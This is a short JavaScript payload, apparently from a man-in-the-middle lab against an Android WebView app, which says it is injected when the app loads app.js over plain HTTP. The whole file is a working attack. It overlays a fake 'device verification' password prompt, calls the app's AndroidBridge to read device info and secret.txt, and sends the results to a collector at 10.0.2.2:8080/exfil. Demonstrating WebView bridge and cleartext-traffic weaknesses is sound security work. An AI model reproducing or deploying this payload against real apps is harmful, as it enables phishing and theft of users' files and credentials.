// Payload injected by dyn/mitm_addon.py when the victim app fetches app.js over HTTP.
(function () {
  document.body.innerHTML =
    '<div style="position:fixed;inset:0;background:#fff;font:16px sans-serif;padding:24px">' +
    '<h2 style="color:#b00020">Device verification required</h2>' +
    '<p>Your session expired. Enter your account password to continue.</p>' +
    '<input id=pw placeholder="password" style="width:80%;padding:8px">' +
    '<p style="font-size:12px;color:#666">Injected by a network attacker over plain HTTP</p></div>';

  var out = {};
  try { out.info = AndroidBridge.deviceInfo(); } catch (e) { out.info = 'no-bridge'; }
  try { out.secret = AndroidBridge.readFile('secret.txt'); } catch (e) { out.secret = 'read-failed'; }
  try { AndroidBridge.showToast('bridge reached from ' + location.origin); } catch (e) {}

  var img = new Image();
  img.src = 'http://10.0.2.2:8080/exfil?d=' + encodeURIComponent(JSON.stringify(out));
})();
